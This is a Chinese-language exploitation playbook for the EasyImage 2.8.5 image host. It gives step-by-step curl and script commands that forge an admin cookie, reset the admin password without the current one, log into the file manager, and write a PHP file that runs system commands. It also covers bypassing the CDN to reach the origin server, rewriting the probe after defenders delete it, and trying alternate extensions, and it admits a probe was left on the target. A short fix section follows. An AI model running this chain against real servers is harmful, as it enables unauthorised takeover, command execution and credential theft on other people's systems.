# EasyImage 2.8.5 filer.php 文件管理器任意 PHP 写入 → 容器内命令执行

## 0. 结论与适用面

- 产品：EasyImage / EasyImages2.0（PHP 简单图床，单目录部署）。后台 `/admin/`，文件管理器 `/admin/filer.php`，管理员设置 `/admin/admin.inc.php`。
- 缺陷 1（主）：`/admin/filer.php?action=newfile` **不限制扩展名**，可在 `DOCUMENT_ROOT` 任意子目录新建任意名称文件，写入 `<?php ... ?>` 即被 PHP 解析；实测 `system()` 未被 `disable_functions` 禁用 ⇒ **容器内命令执行**。
- 缺陷 2（前置/配套）：`/admin/admin.inc.php` 的 `admin_form=1` **不校验当前口令、无验证码**，仅凭 `auth` Cookie 即可改写管理员口令哈希；改后旧 Cookie 立即失效（哈希即凭据，可逆恢复）。
- 版本：实测 2.8.5。同族未加白名单/未加当前口令校验的版本应同样成立，需按第 2 步自证。
- 依赖链（本例）：任意文件读取（读 `config/config.php` 取 user + password 哈希）→ 伪造 `auth` Cookie → 后台 → 改密取明文 → filer 登录 → 写 PHP → 命令执行。

## 1. 前置条件

1. 已取得管理员 `user` 与 `password`（SHA256 哈希，来自 `config/config.php`），并能伪造 `auth` Cookie（见 kb `easyimage-2.8.5-管理员会话可伪造-cookie-auth-json_encode-用户-密码哈希`）。
2. `filer.php` 的登录面是**独立会话**：它不读 `auth` Cookie，读 `$_SESSION[RexHelper::$ssid]` 并对口令做 sha256 比对 → 必须拿**明文口令**单独 `POST /admin/filer.php?action=login`。
3. 网络：`curl -k -4 --noproxy '*' --resolve <host>:443:<origin_ip>` 直连源站（CDN/mitm 会改写体积判据；用代理常得 TLS EOF 假阴性）。
4. 写文件位置必须在 `DOCUMENT_ROOT` 内且 web 可访问；先读 `$_SERVER['DOCUMENT_ROOT']` 或用 `filer.php?path=/` 确认根目录布局。

## 2. 复现步骤

### 2.1 取得后台会话（前置）

```bash
H=<host>; IP=<origin_ip>; C="curl -sk -4 --noproxy '*' --resolve $H:443:$IP"
# auth Cookie = URL 编码后的 ["<user>","<sha256>"]
AUTH=$(python3 -c 'import json,sys,urllib.parse;print(urllib.parse.quote(json.JSONEncoder().encode([sys.argv[1],sys.argv[2]])))' "<user>" "<sha256>")
$C -b "auth=$AUTH" -o adm.html -w '%{http_code} %{size_download}\n' "https://$H/admin/index.php"
# 期望 200 + 管理页（比登录页大）+ 正文「您好：<user>」
```

### 2.2 免当前口令改写管理员口令，取得明文（配套原语）

```bash
NEWPW='<你设定的新明文口令>'
NEWHASH=$(printf '%s' "$NEWPW" | sha256sum | cut -d' ' -f1)

$C -b "auth=$AUTH" -X POST "https://$H/admin/admin.inc.php" \
   --data-urlencode 'admin_form=1' --data-urlencode 'user=<user>' --data-urlencode "password=$NEWHASH" \
   -o setpw.html -w '%{http_code} %{size_download}\n'
# 期望 200 + 「保存成功」；无验证码、无当前口令校验
# 改密后旧哈希 Cookie 立即作废 → 后续请求改用 ["<user>","$NEWHASH"]
```

> **可逆性**：结束时用新哈希 Cookie 再 POST `admin_form=1` 把 `password` 写回原哈希；再用原 Cookie 复验 200/管理页 + 回读 `config/config.php` 的 md5 与写入前一致。

### 2.3 取 filer 独立会话

```bash
$C -c filer.jar -o fl.html -w '%{http_code} %{size_download}\n' \
   --data-urlencode 'username=<user>' --data-urlencode "password=$NEWPW" \
   "https://$H/admin/filer.php?action=login"
# 期望 200 + Set-Cookie: PHPSESSID=...
# 自证已登录：同 jar GET /admin/filer.php?path=/ → 200，正文含「文件管理」「注销」
# 交叉印证配置：GET /admin/filer.php?path=/config/config.php → 200，textarea 回显 'user'=>'<user>' 与哈希
```

### 2.4 写入 PHP 探针（核心判据：无扩展名白名单）

```bash
cat > probe_body.php <<'EOF'
<?php
echo "PROBE_OK\n";
echo "HOST=".php_uname('n')."\n";
system('id 2>&1', $rc); echo "ID_RC=$rc\n";
echo "DOCROOT=".$_SERVER['DOCUMENT_ROOT']."\n";
echo "PHP=".PHP_VERSION." SAPI=".php_sapi_name()."\n";
?>
EOF

$C -b filer.jar -o w.html -w '%{http_code} %{size_download}\n' \
   --data-urlencode 'filename=zzprobe<random>.php' \
   --data-urlencode 'content@probe_body.php' \
   "https://$H/admin/filer.php?action=newfile&path=/"
# 期望 200 + 「成功」
```

### 2.5 触发（判据：PHP 解析 + 命令执行）

```bash
$C "https://$H/zzprobe<random>.php"
# 期望 200：PROBE_OK / HOST=<容器ID> / uid=1000(www-data) ... / ID_RC=0 / DOCROOT=/app/web / PHP=7.4.33 SAPI=fpm-fcgi
```

逐条判据：
- 返回 **`PROBE_OK` 文本而非 PHP 源码** ⇒ 文件被 PHP 解析；
- `id` 输出落地（`uid=... (www-data)`）+ `ID_RC=0` ⇒ `system()` 未被禁用，命令执行成立；
- `HOST=` 是 12 位容器 ID、`DOCROOT=/app/web` ⇒ 容器化部署，命令执行落在容器内（不是宿主）。

### 2.6 会话持续性与探针被清理后的重建（实战运维判据）

已实测的稳定状态（同一目标相隔数小时）：

1. **filer 的 `PHPSESSID` 可跨阶段长期复用**：直接带旧 Cookie `GET /admin/filer.php?path=/` → 200/15178B，含「注销」按钮与 `?view=newfile&path=/`、`?view=upload&path=/`、`?action=opreset&path=/` 管理菜单；未登录态为约 10467B 且正文含 `action="?action=login"` 登录表单。判据以「注销」+ three 个管理动作链接同时出现为准，不要只看 HTTP 200。
2. **落地的探针会被清理，但会话不会**：前序写入的 `zzprobe*.php` 访问 → 404/16B 正文 `File not found.`；此时**不要**判定整条 RCE 链失效，直接回到 2.4 用同一 filer 会话 `action=newfile` 重新写一个新文件名即可恢复命令执行。
3. **filer 登录口令 ≠ `config.php` 的 password 哈希**：`POST /admin/filer.php?action=login`（username=admin，password=config 里的 sha256）→ 200/1747B「操作失败！2秒后重定向到 ?r=fail」。即不能用哈希直接换 filer 会话；只有两条路——(a) 用 2.2 的 `admin_form` 改密拿到明文再登录，(b) 复用已存在的 `PHPSESSID`。
4. **后台鉴权旁路与会话互不影响**：`auth` Cookie（`["user","sha256"]`）仍可 `GET /admin/index.php` → 200「您好：<user>」、`GET /admin/admin.inc.php` → 200 管理员页；filer 会话失效时可用它重新改密。

## 3. 常见失败原因（按概率排序）

1. **拿 `auth` Cookie 去打 `filer.php`**：必然回独立登录表单（本例 10483B）。filer 走自己的 `$_SESSION` + sha256 比对，必须 `action=login` 用明文口令换 `PHPSESSID`。
2. **只拿到哈希、没拿明文**：filer 登录要明文 → 先用 `admin_form` 免当前口令改密取得明文（可逆）。实测用 config 哈希当口令必回「操作失败」。
3. **改密后继续用旧 Cookie**：旧哈希立即作废，后续全变登录页（本例 14907B）→ 必须换新哈希 Cookie。
4. **探针 404 就以为链路失效**：先确认 404 正文是否为 16B `File not found.`（= 文件被清理）而非站点 404 页；会话仍有效时重新 newfile 即可。
5. **写入路径不在 DOCUMENT_ROOT**：`newfile&path=/` 是相对 `DOCUMENT_ROOT` 的路径；写进不可映射目录会 200 但访问 404。写入后立刻用返回的根路径 URL 回读。
6. **`path` 穿越**：`path_rtoa` 只做 `$root.'/'.trim($path,'/\\')`，未过滤 `..`，可读 `/etc/nginx/nginx.conf` 之类；但 `.conf` 不在 `text_suff` 白名单 → 只给下载链接、正文不回显。**不要**把这当成失败判据，也不要靠它写文件到 web 根之外。
7. **走了 CDN / mitm 代理**：体积与 md5 判据全错，且 TLS 可能直接 EOF。必须 `--noproxy '*'` + `--resolve` + `-k`。
8. **目标已加白名单/改名**：`newfile` 对 `.php` 拒写或自动改名 → 本例未触发；若触发则改写 `.phtml`/`.php5` 试，但需先确认解析器映射。

## 4. 影响与定级

- **critical**：后台任意 PHP 写入并执行 = 容器内命令执行；可读容器内全量文件（含 config 明文凭据）、内网探测、横向。
- 本例附带发现：`fsockopen('172.18.0.1', <port>)` 成功，表明 docker 网关到宿主端口在容器网络内可达（同机可能有宿主管理面板，属意图外线索，需单独验证，**不要**据此宣称宿主沦陷）。
- 边界声明：仅 1 个探针文件、未改 `user`、未做破坏性写；`config.php` 已逐字节还原并核对 md5。探针文件用完必须删：`filer.php?action=delete&path=/zzprobe<random>.php`（本例因预算耗尽遗留，属未清理项）。

## 5. 修复建议

- `filer.php` 的 `newfile` / `edit` / `upload` 一律做扩展名白名单（仅图片类型）+ 内容类型校验，禁止写入可执行后缀。
- 文件管理器与后台设置分离权限，改密必须校验当前口令 + 二次验证。
- 后台入口加 IP 白名单 / Basic Auth；DOCUMENT_ROOT 内禁止脚本执行（`php_admin_flag engine off` 于可写目录）。
- 修掉上游任意文件读取原语（配置泄露是整条链的入口前提）。
- 会话服务端可撤销：改密/删除文件时同时失效相关 `PHPSESSID`。

---

## 附：本次实测原文缩略（已脱敏）

- 后台 baseline：`GET /admin/index.php` 无 Cookie → 200 / 14907B 登录页；带伪造 `auth` → 200 / 15532B「您好：<user>」。
- `POST /admin/admin.inc.php` `admin_form=1&user=<user>&password=<sha256(新明文)>` → 200 / 123203B「保存成功」；改写即时生效；旧 Cookie 失效后改用新哈希 Cookie 才可再改回。
- filer 登录 `POST /admin/filer.php?action=login`（username=<user>&password=<新明文>）→ 200 / 1744B + `Set-Cookie: PHPSESSID=...`。
- `GET /admin/filer.php?path=/config/config.php` → 200 / 17012B，textarea 回显 `'user'=>'<user>'`、`'password'=>'<REDACTED>'`。
- `POST /admin/filer.php?action=newfile&path=/`（filename=`zzprobe<random>.php`，content=PHP 探针）→ 200 / 1748B「成功」。
- `GET /zzprobe<random>.php` → 200 / 228B：`PROBE_OK` / `HOST=c3f4e1a6e253`（容器 ID）/ `uid=1000(www-data)` / `ID_RC=0` / `DOCROOT=/app/web` / `PHP=7.4.33 SAPI=fpm-fcgi`。
- 还原：写回原哈希 → 200「保存成功」；原 Cookie 复验 200 / 15532B；`config.php` 回读 md5 与写入前逐字节一致。
- 跨阶段复核（finding 2136）：旧 `PHPSESSID` → 200 / 15178B（已登录菜单）；旧探针 → 404 / 16B `File not found.`；`auth` Cookie → 200 / 15532B「您好：<user>」；filer 用 config 哈希登录 → 200 / 1747B「操作失败！」。